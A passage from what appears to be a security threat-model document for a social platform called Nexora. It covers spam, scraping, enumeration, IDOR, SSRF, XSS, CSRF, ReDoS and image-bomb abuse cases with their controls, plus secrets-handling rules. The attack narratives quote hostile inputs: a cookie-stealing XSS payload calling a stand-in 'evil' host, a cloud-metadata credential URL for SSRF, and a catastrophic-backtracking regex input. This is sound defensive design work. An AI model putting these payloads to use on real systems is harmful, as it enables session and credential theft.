| T-34 | Timing side channel on private-post existence (`404` fast vs slow)                                                                                                                  | B2       | Not-found and not-authorized paths converge on the same code path after the visibility decision; response delay floor of 25 ms on single-resource private reads                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | `backend/api/src/test/java/com/nexora/posts/NotFoundTimingTest.java`                                                    |
| T-35 | Age-gate bypass by editing birth date after signup                                                                                                                                  | B2       | Birth date is write-once at signup; changes require a support case with `admin:user:dob:correct` and evidence; downward changes into a minor band trigger the minor-account policy immediately                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                | `backend/api/src/test/java/com/nexora/identity/BirthDateImmutabilityTest.java`                                          |
| T-36 | Passwordless passkey sign-in abused: challenge replay, credential-id probing, cloned authenticator, lockout of the owner, or a second-factor ceremony redeemed without the password | B2       | `POST /auth/webauthn/login/options` takes no input and returns the same shape to everyone (empty `allowCredentials`, `userVerification: required`); the challenge row is the nonce — single-use (spent in its own `REQUIRES_NEW` transaction before the signature is checked), 5-minute TTL, device-bound, account-less, and only an account-less `ASSERTION` row qualifies. `POST /auth/webauthn/login` resolves by credential id **and** user handle, verifies with UV required, refuses a regressed sign counter, then checks account state and the login lockout. Every refusal of the passkey is one `401 PASSKEY_NOT_ACCEPTED`; failures are recorded as `FAILED_UNKNOWN_ACCOUNT` / `FAILED_MFA` (never `FAILED_CREDENTIALS`, so a stranger holding a credential id cannot lock out the owner's password). Metered fail-closed per IP+device (`passkey.signin`, 10 / 10 min) and per IP (`passkey.signin.ip`, 60 / 10 min). Success opens the session through `LoginService.completeLogin` like a password: login history, new-device alert, suspicious-login detection. `amr: ["webauthn"]`, which existing policy (`NexoraPrincipal.mfaSatisfied`/`webauthnSatisfied`) treats as MFA and as the staff hardware factor | `backend/api/src/test/java/com/nexora/auth/domain/PasskeySignInCeremonyTest.java`, `apps/web/e2e/passkey-login.spec.ts` |

---

## 7. Abuse cases in detail

Each abuse case follows the same shape: **Attack narrative → Preconditions → Detection signals →
Controls (with owner) → Response → Honest residual risk.**

### 7.1 Trust levels (referenced throughout)

Rate budgets are not flat. Every account carries a trust level computed hourly by
`com.nexora.security.domain.TrustLevelCalculator` and cached in Redis
(`nexora:v1:trust:{userId}`, TTL 1 h, recomputed on demand if absent).

| Level | Criteria (all must hold)                                                                                       | Effect                                                                                                                       |
| ----- | -------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------- |
| `T0`  | New account, or unverified contact, or active strike ≥ 2                                                       | Minimum budgets; cannot DM non-friends; links stripped from posts to non-followers; not eligible for recommendation surfaces |
| `T1`  | Verified email or phone, account age ≥ 24 h, no active strike above severity 2                                 | Standard budgets                                                                                                             |
| `T2`  | Account age ≥ 30 d, ≥ 5 mutual connections, no strike in 90 d                                                  | Elevated budgets                                                                                                             |
| `T3`  | Account age ≥ 180 d, verified contact, no strike in 180 d, or `CREATOR`/`BUSINESS` with completed verification | Highest budgets; eligible for higher media limits                                                                            |
| `TR`  | Restricted (post-enforcement)                                                                                  | Read-mostly: cannot create posts, comments, follows, or messages for the restriction duration                                |

Trust level is an input to rate limits and to moderation triage. It is **never** a substitute for
an authorization check.

### 7.2 Mass account creation

**Attack narrative.** An operator buys 20 000 email addresses on a disposable domain and 5 000
VoIP numbers, drives an emulator farm with 300 device profiles, and registers accounts at ~40/min.
Accounts idle for a week to defeat naive age checks, then start posting scam links.

**Preconditions.** Public signup, cheap contact supply, no per-cluster accounting.

**Detection signals.**

| Signal                                                                                              | Source                                               |
| --------------------------------------------------------------------------------------------------- | ---------------------------------------------------- |
| Signups per IP / per /24 / per ASN per hour                                                         | `platform.ratelimit` counters                        |
| Repeated `X-Nexora-Device-Id`, or device id entropy that looks generated                            | `identity_signup_attempt.device_id`                  |
| Email local-part patterns (`name+NNN@`, high edit-distance clustering)                              | `SignupRiskPolicy`                                   |
| Disposable/short-lived email domain, VoIP/virtual number range                                      | Domain and number-range deny-lists, refreshed weekly |
| Identical client fingerprint tuple `(platform, appVersion, locale, tz, screen)` across many signups | `identity_signup_attempt`                            |
| Verification completed from a different ASN than the signup                                         | `identity_verification_attempt`                      |
| Post-activation behavioural synchrony (same first action within seconds across accounts)            | `RegistrationClusterService`                         |

**Controls.**

| Control                                                                                                                                              | Owner                                             |
| ---------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------- |
| Email or phone verification required before any reach-granting action (post to non-followers, DM non-friends, follow > 10, comment on others' posts) | `com.nexora.identity.domain.ReachGateService`     |
| Composite rate limiting on `(ip, /24, deviceId, emailDomain)` — the _most restrictive_ bucket wins                                                   | `platform.ratelimit.CompositeKeyLimiter`          |
| Escalating friction: proof-of-work (scrypt challenge, 500 ms client cost) on burst, then CAPTCHA, then hard block for the cluster                    | `identity.domain.SignupFrictionLadder`            |
| Persistent registration cluster id so enforcement can act on the cluster                                                                             | `identity.domain.RegistrationClusterService`      |
| `T0` trust level: no DMs to non-friends, no outbound links, no recommendation eligibility                                                            | `security.domain.TrustLevelCalculator`            |
| Deny-lists for disposable domains and VoIP ranges, with an appeal path for false positives                                                           | `identity.infrastructure.ContactReputationClient` |

**Response.** Cluster-level enforcement: `moderation:bulk:execute` on the cluster with reason
`COORDINATED_INAUTHENTIC_BEHAVIOUR`; the cluster id is retained for 180 days so re-registration
from the same signals is throttled from the first request.

**Residual risk.** A patient operator using real SIMs, real devices, and human-paced behaviour will
get accounts. Those are caught downstream by content signals and reports, not at signup.

### 7.3 Follow spam

**Attack narrative.** 500 accounts each follow 3 000 targets to trigger follow-back notifications
that drive profile visits to a scam link in the bio, then unfollow to keep ratios plausible.

**Detection signals.** Follows/hour and /day per account; reciprocity ratio;
follow-then-unfollow within 72 h; identical target sets across accounts (Jaccard > 0.6);
targets drawn from a single community or hashtag; bio contains a link and the account is `T0`.

**Controls.**

- Hard hourly burst cap (20) and daily cap by trust level (T0 30 / T1 150 / T2 500 / T3 1 000).
- Unreciprocated brake: `following / max(followers,1) > 5 && following > 500` halves the daily cap.
- Churn rule: following the same target more than twice in a rolling 7 days ⇒ `FOLLOW_CHURN_BLOCKED`.
- Target-set similarity job clusters accounts with Jaccard > 0.6 over a 24 h window and opens a
  `PLATFORM_MANIPULATION` case for the cluster.
- Follow notifications from `T0` accounts are batched into a daily digest rather than pushed
  individually, which removes the notification payoff.
- Bio links on `T0` accounts are rendered as plain text (not clickable) and are `nofollow`.

**Owner.** `com.nexora.socialgraph.domain.FollowRatePolicy`,
`com.nexora.socialgraph.domain.FollowChurnDetector`,
`com.nexora.notifications.domain.FollowNotificationBatcher`.

**Residual risk.** Slow, low-volume follow spam is economically viable and will reach some users;
per-user "who can follow me" settings and the report path are the backstop.

### 7.4 DM spam

**Attack narrative.** A farm sends 200 000 first-contact messages containing a shortened link to a
crypto-investment site, one message per recipient, spread across 2 000 accounts to stay under
per-account caps.

**Detection signals.** New conversations initiated per hour; distinct-recipient count with ~zero
replies; message body SimHash clustering across senders; shortened/low-reputation domains in first
contact; recipient-side report and block rate per sender; sends to recipients with no graph path.

**Controls.**

| Layer           | Control                                                                                                                                                                                                                                                                                   |
| --------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Consent         | `privacy.messages.who_can_message` ∈ {EVERYONE, FOLLOWERS, FRIENDS, FRIENDS_OF_FRIENDS, CLOSE_FRIENDS, NO_ONE}; default `FRIENDS_OF_FRIENDS`. Non-permitted senders get `404 USER_NOT_FOUND` on conversation create when the target is not discoverable, else `403 MESSAGE_NOT_PERMITTED` |
| Request folder  | Messages from non-friends land in **Requests**: no push, no badge, preview text hidden until accepted; declining silently blocks further requests from that sender                                                                                                                        |
| Volume          | New conversations/day by trust level: T0 20, T1 50, T2 200, T3 500. Per-(sender→recipient) unanswered cap of 5                                                                                                                                                                            |
| Content         | Cross-recipient duplicate detection (SimHash distance ≤ 3 over ≥ 5 recipients in 1 h) ⇒ throttle sender and open a `SPAM` case                                                                                                                                                            |
| Links           | First-contact messages containing a domain with reputation below threshold are rejected with `MESSAGE_BLOCKED_LINK_POLICY`; URL shorteners are resolved (via `SafeHttpClient`) before reputation lookup                                                                                   |
| Recipient tools | One-tap report-and-block; "block and delete conversation"; bulk-decline all requests                                                                                                                                                                                                      |

**Owner.** `com.nexora.messaging.domain.MessageSendPolicy`,
`com.nexora.messaging.domain.DuplicateMessageDetector`,
`com.nexora.privacy.api.PrivacyDecisionService`.

**Residual risk.** Users who set `who_can_message = EVERYONE` accept more exposure; we surface that
tradeoff in the setting's help text rather than silently overriding their choice.

### 7.5 Scraping via pagination

**Attack narrative.** Attacker authenticates one account, then walks `GET /api/v1/users/{id}/followers`
for every discovered user, harvesting the social graph breadth-first: 50 records per call,
20 calls/s, ~86 M records/day if unchecked.

**Detection signals.** Read/write action ratio > 200:1; distinct target users per hour; cursor
depth per endpoint; near-constant inter-request interval (low jitter variance); zero session
interaction events (no reactions, no dwell); breadth-first traversal shape in the target sequence.

**Controls.**

1. **Signed, bound cursors.** `SignedCursor` payload is `{sortKey, id, principalId, endpointId,
filterHash, issuedAt}` HMAC-SHA256'd with a rotating key. A cursor issued to user A on endpoint E
   is rejected (`INVALID_CURSOR`) for user B or endpoint F. Cursors expire after 1 hour, which caps
   how long a harvesting run can be resumed without re-listing.
2. **No offset pagination anywhere on social surfaces** (canonical §10.5) — there is no way to jump
   to record 1 000 000.
3. **Read budgets.** Per-identity 24 h sliding budgets: profile reads 5 000, follower/following
   list pages 2 000, post list pages 10 000, search 1 000. Exceeding returns `429 RATE_LIMITED`
   with `Retry-After` and increments a security counter.
4. **Privacy-aware lists.** Follower/following lists are served only when
   `privacy.friends_list.visibility` / `privacy.following_list.visibility` permits the viewer;
   otherwise `404`. Counts may still be shown per the setting's `count_visible` sub-flag.
5. **Traversal detector.** `ScrapingDetector` scores (distinct-targets, jitter variance,
   engagement-free ratio, cursor depth) hourly; score ≥ 0.8 ⇒ soft challenge, ≥ 0.9 ⇒ read budget
   cut by 90 % and a `PLATFORM_MANIPULATION` case.
6. **Search-engine indexing** is controlled by `privacy.search_engine_indexing` (default
   `false` for new accounts): when false, SSR emits `X-Robots-Tag: noindex, nofollow`, omits the
   page from `sitemap.xml`, and renders no JSON-LD.

**Owner.** `platform.pagination.SignedCursor`, `platform.ratelimit.ReadBudgetLimiter`,
`com.nexora.security.domain.ScrapingDetector`, `apps/web/src/app/(profile)/[handle]/page.tsx`.

**Residual risk.** Distributed scraping across many authenticated accounts defeats per-identity
budgets. Cluster-level detection (shared device/IP/behaviour) is the next line and is imperfect.

### 7.6 Enumeration via username / email / phone lookup

**Attack narrative.** Attacker uploads 10 M phone numbers to "find friends" to map numbers → real
identities, or probes signup with an email list to learn who has an account.

**Controls, endpoint by endpoint.**

| Endpoint                                      | Behaviour                                                                                                                                                                                                                                                                                                                                                                                                                |
| --------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `GET /api/v1/users/handle-available?handle=x` | Requires authentication; 30/hour/identity; returns `{available: boolean}` only; reserved/blocked handles also report `false` so the reserved list is not mappable                                                                                                                                                                                                                                                        |
| `POST /api/v1/identity/contacts/discover`     | Body accepts only `sha256(normalizedContact + serverPepper)` values computed client-side after the server supplies the pepper; the caller must have a verified contact of the same type; max 100 hashes/request, 1 000/day; matches returned only where `privacy.email_discoverability` / `privacy.phone_discoverability` permits the caller; unmatched hashes are not echoed back; the raw contact list is never stored |
| `POST /api/v1/auth/signup`                    | Always `202 Accepted` with the same body. If the address exists, the _existing_ owner receives an "someone tried to sign up with your address" email; the caller learns nothing                                                                                                                                                                                                                                          |
| `POST /api/v1/auth/login`                     | Uniform `401 INVALID_CREDENTIALS`; unknown users still incur an Argon2id verification against a dummy hash so timing matches                                                                                                                                                                                                                                                                                             |
| `POST /api/v1/auth/password-reset`            | Always `202`; identical body; email sent only if the address exists                                                                                                                                                                                                                                                                                                                                                      |
| `GET /api/v1/users/{handle}`                  | Honours `privacy.profile.visibility`; non-permitted viewers get `404 USER_NOT_FOUND`, identical to a genuinely absent handle                                                                                                                                                                                                                                                                                             |
| `GET /api/v1/search`                          | People results filtered by `privacy.profile.searchability`; excluded users are absent, not marked hidden                                                                                                                                                                                                                                                                                                                 |

**Detection signals.** Discovery calls per identity per day; ratio of hashes submitted to matches
returned (a real address book matches 5–30 %; a probing list matches < 1 %); handle-availability
probe rate; signup attempts per IP with distinct emails.

**Owner.** `com.nexora.identity.web.ContactDiscoveryController`,
`com.nexora.identity.domain.ContactHashMatcher`, `com.nexora.auth.domain.UniformResponseDelay`.

**Residual risk.** Hashed matching still confirms membership for the hashes submitted; the pepper
and the volume caps limit scale but do not eliminate it. Users who set discoverability to `NO_ONE`
are fully excluded.

### 7.7 IDOR on posts / conversations / media

**Attack narrative.** Attacker collects UUIDs from public surfaces (shared links, embed previews,
notification payloads) and replays them against read endpoints hoping one skips the visibility gate.

**Structural controls.**

1. **One gate, no bypass.** Every read of a post, comment, story, media item, or message goes
   through the owning module's read service, which calls
   `PrivacyDecisionService.canView(viewer, target)`. Controllers never touch repositories directly —
   enforced by `ArchUnit` rule _"web must not depend on infrastructure"_.
2. **Deny by default at the endpoint layer.** `platform.security` fails application startup if any
   controller method lacks an authorization declaration.
3. **Guards over ids.** `IsPostAuthor`, `IsConversationMember`, `IsMediaOwner`,
   `IsCommunityMember` (see `RBAC_MATRIX.md#abac-guards`) resolve membership/ownership from the
   database using the authenticated principal; request-supplied ids are only lookup keys.
4. **404, not 403.** For private resources, unauthorized reads return `404` with the resource's
   not-found code (canonical §7), so a probe cannot distinguish "exists but hidden" from "absent".
5. **Media is double-gated.** `GET /api/v1/media/{id}/url` runs the visibility check and only then
   mints a 5-minute signed URL scoped to that one object. Media is never served through the API
   pods (canonical §10.4).
6. **Batch endpoints are per-item filtered.** `POST /api/v1/posts/batch` returns only permitted
   items and does not report which ids were denied.

**Verification.** `PostVisibilityAuthorizationTest` runs the full matrix: 6 audience values ×
{author, close friend, friend, follower, stranger, blocked, logged-out} × {active, suspended,
deactivated, deleted author}. `ConversationMembershipAuthorizationTest` and
`MediaAccessAuthorizationTest` mirror it. A new audience value cannot be added without extending
the matrix — the test enumerates the enum and fails on unhandled values.

**Residual risk.** A newly added read path that bypasses the read service would be a real hole; the
ArchUnit + startup-coverage tests exist precisely to make that impossible to merge quietly.

### 7.8 Privilege escalation via the role field

**Attack narrative.** `PATCH /api/v1/users/me` with `{"displayName":"x","role":"ADMIN"}`, or a
signup payload with `"roles":["MODERATOR"]`, or a JWT with a hand-edited `roles` claim.

**Controls.**

- Roles are never accepted from a client payload (canonical §5). Request records physically lack
  the field, and `FAIL_ON_UNKNOWN_PROPERTIES=true` turns an attempt into `400 VALIDATION_FAILED`.
- The JWT carries only `sub`, `sid`, `iat`, `exp`, `iss`, `aud`, `jti`, and `amr`. **No role or
  permission claim exists in the token.** `PrincipalLoader` resolves roles and permissions from
  `identity_user_role` on every request (cached 30 s in Redis, invalidated on grant/revoke), so a
  revoked role stops working within 30 seconds without waiting for token expiry.
- `admin:role:grant` / `admin:role:revoke` are `ADMIN`-only, deny self-targeting via `IsNotSelf`,
  require a justification, and write `security_audit_event` in the same transaction as the grant.
- Granting `SUPER_ADMIN` requires `TwoPersonApproval`.
- ArchUnit test forbids `role`, `roles`, `permissions`, `isStaff`, `verified`, `strikeCount` as
  fields on any type whose name ends in `Request`.

**Residual risk.** None structural at the API. The remaining path is a compromised `ADMIN` account,
which is covered by staff MFA, session limits, and audit alerting on role grants.

### 7.9 Signed-URL abuse

Two distinct abuses:

**(a) Read-URL sharing.** A user with legitimate access to a `FRIENDS` photo copies the signed URL
into a public forum.

- TTL for private media is 5 minutes (public media 60 minutes). The URL dies quickly.
- The signature is scoped to a single object key and method; it cannot be edited into a different key.
- Signed URLs are excluded from logs, from analytics events, and from error messages.
- Re-issuing requires passing the visibility gate again, so revoking a friendship or applying a
  block immediately stops further access.
- Screenshots and downloads remain possible. We state this plainly in the UI: "People who can see
  this can save it."

**(b) Upload-URL abuse.** Attacker requests an upload ticket and tries to write outside their prefix
or store non-media content.

- Object key is generated server-side as `{ownerId}/{mediaId}/original.{ext}`; the client cannot
  choose it.
- The presigned PUT pins `Content-Type` and `Content-Length` (exact match) and allows exactly one
  object.
- Uploads land in `nexora-uploads`, which has no public read and is not a CDN origin.
- `MediaValidationWorker` verifies magic bytes against the declared type, runs `ImageBombGuard`,
  runs the configured malware scanner (`NEXORA_MALWARE_SCANNER`, ClamAV in staging/production),
  strips metadata, produces variants, and only then copies into `nexora-media`.
- Unclaimed upload tickets and orphaned objects are deleted after 24 hours by
  `OrphanUploadReaperWorker`.
- Perceptual hashes of accepted images are recorded so known-bad content can be blocked on re-upload.

### 7.10 SSRF via link unfurling

**Attack narrative.** Attacker posts `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
or a host whose DNS resolves to `10.0.3.14`, then reads the unfurl preview to exfiltrate internal
data. Variants: DNS rebinding (public on first resolve, internal on second), redirect chain into
internal space, `http://[::ffff:127.0.0.1]`, decimal/octal IP encodings, and a 30 GiB response body.

**Controls in `platform.http.SafeHttpClient`.**

| Control           | Detail                                                                                                                                                                                      |
| ----------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Scheme allowlist  | `http`, `https` only                                                                                                                                                                        |
| Resolve-then-pin  | Hostname resolved once; every resolved address checked against the deny-list; the **pinned IP** is used for the connection so a second resolution cannot differ (defeats rebinding)         |
| IP deny-list      | `0.0.0.0/8`, `10/8`, `100.64/10`, `127/8`, `169.254/16`, `172.16/12`, `192.0.0/24`, `192.168/16`, `198.18/15`, `224/4`, `240/4`, `::1/128`, `fc00::/7`, `fe80::/10`, IPv4-mapped IPv6 forms |
| Redirects         | Max 3, each target re-validated from scratch; cross-scheme downgrade rejected                                                                                                               |
| Timeouts / size   | 5 s connect, 5 s read, 10 s total, 512 KiB body cap, streamed and truncated                                                                                                                 |
| Content types     | `text/html`, `application/xhtml+xml` only for unfurl; image fetch for preview thumbnails goes through the same client with an image content-type allowlist and its own 2 MiB cap            |
| Network isolation | Unfurl worker runs in a dedicated subnet; NAT egress restricted to TCP 80/443; no VPC endpoints attached; IMDSv2 with `http-put-response-hop-limit=1`                                       |
| Output handling   | Only `title`, `description`, `siteName`, `imageUrl`, `canonicalUrl` are extracted, length-capped, HTML-unescaped then stored as plain text; headers and raw bodies are never surfaced       |
| Caching           | Unfurl results cached 24 h keyed by normalized URL so repeated posts do not repeatedly hit the origin                                                                                       |

**Verification.** `SafeHttpClientSsrfTest` covers each deny-list family, the redirect cases, the
rebinding case (mock resolver returning public then private), and body truncation.

### 7.11 XSS via post content

**Attack narrative.** Post body contains `<img src=x onerror=fetch('//evil/'+document.cookie)>`,
or a `javascript:` URL in a bio link, or an SVG upload with an embedded script, or a mention entity
whose display text contains markup.

**Layered controls.**

1. **No HTML in, no HTML out.** Content is stored as plain text plus a structured entity list
   (`{type: MENTION|HASHTAG|LINK, offset, length, targetId|url}`). The API never returns markup.
2. **Rendering.** `apps/web/src/components/content/RichText.tsx` walks the entity list and emits
   React elements. `dangerouslySetInnerHTML` is an ESLint **error** repo-wide with no allowlist.
   Flutter renders via `TextSpan`, which cannot execute markup.
3. **URL hygiene.** Link entities must parse as `http`/`https`/`mailto`; anything else is rendered
   as inert text. Outbound links get `rel="nofollow ugc noopener noreferrer"` and
   `target="_blank"`.
4. **CSP.** `default-src 'self'; script-src 'self' 'nonce-{n}' 'strict-dynamic'; style-src 'self'
'nonce-{n}'; img-src 'self' https://cdn.nexora.example data:; connect-src 'self'
https://api.nexora.example wss://api.nexora.example; object-src 'none'; base-uri 'none';
frame-ancestors 'none'; form-action 'self'`. Nonce generated per request in Next.js middleware.
   Report-only endpoint collects violations for a release, then enforce.
5. **SVG.** SVG uploads are rejected for avatars and post media (`UNSUPPORTED_MEDIA_TYPE`).
   Any SVG that enters the system (e.g. a page logo, staff-uploaded) is rasterised to PNG on ingest.
6. **Cookies.** Session cookies are `HttpOnly`, so even a successful script cannot read them; the
   damage ceiling is same-origin requests, which CSRF tokens and `Sec-Fetch-Site` checks constrain.
7. **Additional headers.** `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`,
   `Permissions-Policy: camera=(), microphone=(), geolocation=()`, `Cross-Origin-Opener-Policy: same-origin`,
   `Cross-Origin-Resource-Policy: same-site`.

**Verification.** `apps/web/tests/security/xss-payloads.spec.ts` injects a 20-payload corpus into
post body, comment body, bio, display name, community description, and page description, then
asserts no script execution and no unescaped markup in the DOM.

### 7.12 CSRF on the cookie-auth web session

**Attack narrative.** `evil.com` posts a form to `nexora.example/api/bff/posts` while the victim is
logged in, creating a post or, on the admin app, suspending an account.

**Controls.**

| Control              | Detail                                                                                                                                                                                                 |
| -------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Cookie policy        | Web: `SameSite=Lax`, `Secure`, `HttpOnly`, `Path=/`. Admin: `SameSite=Strict` and a distinct cookie name and host                                                                                      |
| Token                | Double-submit: a random 32-byte token in a non-`HttpOnly` cookie plus an `X-Nexora-Csrf` header; compared with `MessageDigest.isEqual` (constant time). Token rotates on login and on privilege change |
| Origin checks        | Server rejects state-changing requests whose `Origin` is absent-and-not-same-site, or not in the allowlist; `Sec-Fetch-Site: cross-site` is rejected outright                                          |
| Method discipline    | `GET`/`HEAD` never change state; the BFF exposes mutations only on `POST`/`PATCH`/`DELETE`                                                                                                             |
| Auth-mode separation | The Spring API accepts **bearer tokens only**. Cookies are terminated at the Next.js BFF, so a browser-initiated cross-site request cannot authenticate to the API at all                              |
| Sensitive actions    | Password change, email/phone change, MFA changes, and all admin destructive actions require `StepUpRecent(15m)` re-authentication regardless of CSRF state                                             |

**Verification.** `apps/web/tests/security/csrf.spec.ts` (cross-origin form post, missing header,
mismatched token, `GET`-based mutation attempt) and `OriginValidationFilterTest`.

### 7.13 ReDoS

**Attack narrative.** A 10 KiB post body of `"a"*5000 + "!"` fed to a naive
`(\w+\s?)+$` mention pattern pins a CPU for minutes; 50 such requests exhaust the pool.

**Controls.**

- **Structural:** entity extraction is a single-pass linear scanner
  (`platform.text.LinearScanner`) with no regex at all. It tracks code points, grapheme
  boundaries, and emits mention/hashtag/URL spans in O(n).
- **Policy:** regex on user input is permitted only via `platform.text.BoundedRegex`, which
  rejects patterns containing nested quantifiers or backreferences at construction time, requires
  anchors, and runs the match on a virtual thread with a 100 ms watchdog. Timeout ⇒
  `400 VALIDATION_FAILED` and a security counter increment.
- **Static analysis:** Semgrep rules `nexora-no-dynamic-pattern-compile` and
  `nexora-no-nested-quantifier` fail CI.
- **Input caps:** post body 5 000 chars, comment 2 000, bio 300, display name 50, community
  description 2 000, message 4 000. Caps are enforced on code points, not bytes.
- **Fuzz coverage:** `ContentEntityExtractorFuzzTest` (jqwik, 10 000 generated adversarial inputs)
  asserts p99 latency under 5 ms and no exceptions.
- Client-side: the same caps are mirrored in `packages/validation` so the web and mobile clients
  reject early — but the server never trusts that.

### 7.14 Zip and image bombs

**Attack narrative.** Upload a 4 KiB PNG that decodes to 64 000 × 64 000 pixels (12 GiB in memory),
a GIF with 20 000 frames, a nested-zip renamed to `.jpg`, or an MP4 with a pathological
moov atom that makes `ffmpeg` allocate unboundedly.

**Controls (all in `MediaValidationWorker`, before any decode).**

| Stage                 | Check                                                                                                                                                                                                                                |
| --------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| 1. Size               | Reject above `NEXORA_MEDIA_MAX_IMAGE_BYTES` (25 MiB) / `NEXORA_MEDIA_MAX_VIDEO_BYTES` (512 MiB) — also enforced by the presigned `Content-Length` condition                                                                          |
| 2. Magic bytes        | Declared `Content-Type` must match the sniffed type. Archive signatures (`PK\x03\x04`, `\x1f\x8b`, `Rar!`, `7z\xbc\xaf`), ELF/Mach-O/PE, and script shebangs are rejected outright. No archive format is accepted anywhere in Nexora |
| 3. Header-only parse  | Read image header without decoding pixels. Reject if `width*height > 50 MP`, any dimension > 12 000, frame count > 300, or colour depth > 16 bits/channel                                                                            |
| 4. Polyglot detection | Reject files whose trailing bytes after the image terminator exceed 1 KiB, and files containing `<script`, `<?php`, or `<!DOCTYPE html` in the first 8 KiB                                                                           |
| 5. `ffprobe` gate     | Video duration ≤ `NEXORA_MEDIA_MAX_VIDEO_SECONDS` (600), resolution ≤ 4096×2160, streams ≤ 4, no attached-pic streams beyond one cover, container in {mp4, mov, webm}                                                                |
| 6. Sandbox            | Decode/transcode in a container: 1 GiB memory limit, 2 CPU, `--network=none`, read-only root filesystem, `tmpfs` scratch of 2 GiB, non-root uid, seccomp default profile, 120 s SIGKILL                                              |
| 7. Malware            | `NEXORA_MALWARE_SCANNER=clamav` in staging/production; a scan failure fails the upload closed (`MEDIA_REJECTED`), never open                                                                                                         |
| 8. Blast radius       | Worker crash affects one job; the job dead-letters after 5 attempts and the user sees `MEDIA_PROCESSING_FAILED`                                                                                                                      |

**Verification.** `ImageBombGuardTest` with a committed fixture corpus (decompression-bomb PNG,
5 000-frame GIF, zip-as-jpg, JPEG/HTML polyglot, 4-hour MP4 header).

### 7.15 Notification-based harassment

**Attack narrative.** Harasser and three sock puppets tag the victim in 200 posts, mention them in
500 comments, and react-then-unreact repeatedly to generate a flood of pings.

**Controls.**

| Layer          | Control                                                                                                                                                                                                                         |
| -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Consent        | `privacy.mentions.who_can_mention` and `privacy.tags.who_can_tag` (both default `FRIENDS_OF_FRIENDS`); `privacy.tags.review_required` (default `true`) means a tag never appears on the victim's profile until approved         |
| Pair caps      | Max 5 notifications per (actor → target) per hour, 15 per day. Beyond that, notifications are dropped for that pair. The underlying content still exists and is still reportable — we do not fabricate a "delivered" state      |
| Aggregation    | `NotificationAggregator` collapses repeated events (`3 people reacted to your post`) and debounces react/unreact churn with a 60 s settle window                                                                                |
| Block/mute     | Blocked actors generate no notification in either direction; muted actors generate no notification but content remains visible if the viewer navigates to it; `restrict` routes the actor's comments to approval-only           |
| Brigading      | ≥ 3 distinct accounts younger than 30 days notifying one target within 1 hour ⇒ `HARASSMENT_BRIGADING` case at severity 4, plus temporary "mentions from non-followers" suppression for the victim, offered as a one-tap toggle |
| Victim tooling | "Limit interactions" mode: for 7 days, only followers older than 7 days can comment, mention, or DM. Reachable from any report screen                                                                                           |
| Enforcement    | Repeat mention-bombing maps to `HARASSMENT_OR_BULLYING` in `MODERATION_SYSTEM.md` §2 and is eligible for feature restriction before suspension                                                                                  |

**Residual risk.** A harasser can still post about the victim publicly without tagging. That is a
content-moderation case, not a notification control, and the taxonomy covers it.

---

## 8. Secrets management

### 8.1 Placement rules

| Secret class                                                                                                                    | Storage                                                                                            | Access path                                                                                                                                                                | Never                                                                               |
| ------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| Database credentials, JWT signing keys, CDN signing key, third-party API keys (SES, SNS/Twilio, FCM/APNs, OAuth client secrets) | **AWS Secrets Manager**, one secret per logical credential, KMS CMK per environment                | Fetched at pod start via IRSA (IAM Roles for Service Accounts) into memory by `com.nexora.platform.config.SecretsManagerPropertySource`; refreshed on a 15-minute schedule | Never in env vars in the task definition, never on disk, never in a container image |
| Non-secret configuration that still varies per environment (bucket names, endpoints, TTLs, feature defaults)                    | **AWS SSM Parameter Store** (`String` / `StringList`) under `/nexora/{env}/...`                    | Same property-source mechanism                                                                                                                                             | —                                                                                   |
| Encryption keys for data at rest                                                                                                | **AWS KMS** CMKs, one per data class (`rds`, `s3-media`, `s3-exports`, `backups`, `audit-archive`) | Key policy grants only the specific service role; automatic annual rotation enabled                                                                                        | Never exported; no plaintext key material ever leaves KMS                           |
| Break-glass credentials (`SUPER_ADMIN` recovery codes, root account MFA)                                                        | Sealed physical/offline storage plus a Secrets Manager secret that requires two-person MFA to read | Documented break-glass runbook `docs/operations/BREAK_GLASS.md`                                                                                                            | Never in a password manager shared vault with broad membership                      |
| CI/CD cloud access                                                                                                              | **GitHub OIDC → AWS IAM role**, no static keys                                                     | Short-lived STS credentials scoped per workflow                                                                                                                            | No `AWS_ACCESS_KEY_ID` secret in GitHub for deploys                                 |
| Local development values                                                                                                        | `.env` on the developer machine, created from `.env.example`                                       | `docker compose` + Spring `local` profile                                                                                                                                  | `.env` is **never** committed                                                       |

### 8.2 The `.env` contract

1. `.env.example` is the **contract**: every variable the system reads must appear there with a
   safe placeholder or a local-only default, plus a comment explaining it. A PR that introduces a
   new configuration key without updating `.env.example` fails CI (`scripts/verify.sh` diffs the
   set of keys referenced in code against the file).
2. `.env` is **never** committed. `.gitignore` blocks `.env` and `.env.*` while explicitly
   un-ignoring `.env.example`. gitleaks runs pre-commit and in CI over full history.
3. `.env.example` contains **no real credentials**, ever — placeholders are prefixed `CHANGE_ME`
   and local defaults are suffixed `_local_only`.
4. Production and staging **do not use `.env` files at all**. Configuration arrives from Secrets
   Manager and SSM. `NEXORA_ENV=production` makes the application fail fast at startup if it
   detects a `.env` file on the classpath or working directory, or if any secret still holds a
   `CHANGE_ME` value.
5. Any value that is a secret is typed as `com.nexora.platform.config.SecretString`, whose
   `toString()` returns `"***"` and which is excluded from actuator config endpoints.

### 8.3 Rotation policy

| Secret                           | Interval                                    | Mechanism                                                                                                                                                               | Blast radius during rotation                        |
